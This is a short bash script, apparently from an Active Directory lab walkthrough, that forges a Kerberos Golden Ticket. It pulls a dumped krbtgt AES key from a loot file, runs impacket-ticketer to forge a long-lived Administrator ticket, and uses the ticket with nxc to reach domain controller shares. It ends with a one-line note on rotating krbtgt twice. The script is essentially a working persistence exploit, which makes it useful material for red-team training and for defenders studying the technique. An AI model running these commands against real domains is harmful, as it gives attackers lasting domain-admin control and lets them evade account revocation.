#!/usr/bin/env bash
# Persistence: forge a "classic" Golden Ticket in NORTH using the dumped
# krbtgt hash, then prove it provides DA access *months from now* even if
# the original foothold (jon.snow) is disabled or the SQL service rotates.

set -u

NORTH_SID="S-1-5-21-2648366939-841723541-3206940303"
KRBTGT_AES=$(grep -E "^krbtgt:aes256-cts-hmac-sha1-96:" \
  /home/kali/Desktop/GOAD-DOC/4.5_domain-dominance/_loot/dcsync_north.ntds.kerberos | cut -d: -f3)

echo "[*] Forge a Golden Ticket for the real Administrator (RID 500) — 10-year validity"
cd /tmp && rm -f Administrator.ccache
impacket-ticketer \
  -aesKey "${KRBTGT_AES}" \
  -domain-sid "${NORTH_SID}" \
  -domain north.sevenkingdoms.local \
  -user-id 500 \
  Administrator

echo
echo "[*] Ticket details:"
ls -la /tmp/Administrator.ccache

echo
echo "[*] Use the forged ticket — auth happens entirely offline from real credentials"
export KRB5CCNAME=/tmp/Administrator.ccache
nxc smb winterfell.north.sevenkingdoms.local --use-kcache -k --shares 2>&1 | tail -10

echo
echo "[*] PROOF: ticket is accepted because it's signed by krbtgt, no LDAP lookup of the user happens."
echo "[*] This is persistent: even if jon.snow is deleted, this ticket keeps working until krbtgt is reset *twice*."
echo
echo "[*] Defensive note: rotating the krbtgt password twice (once is not enough — there's an N and N-1 key) invalidates ALL existing Golden Tickets."
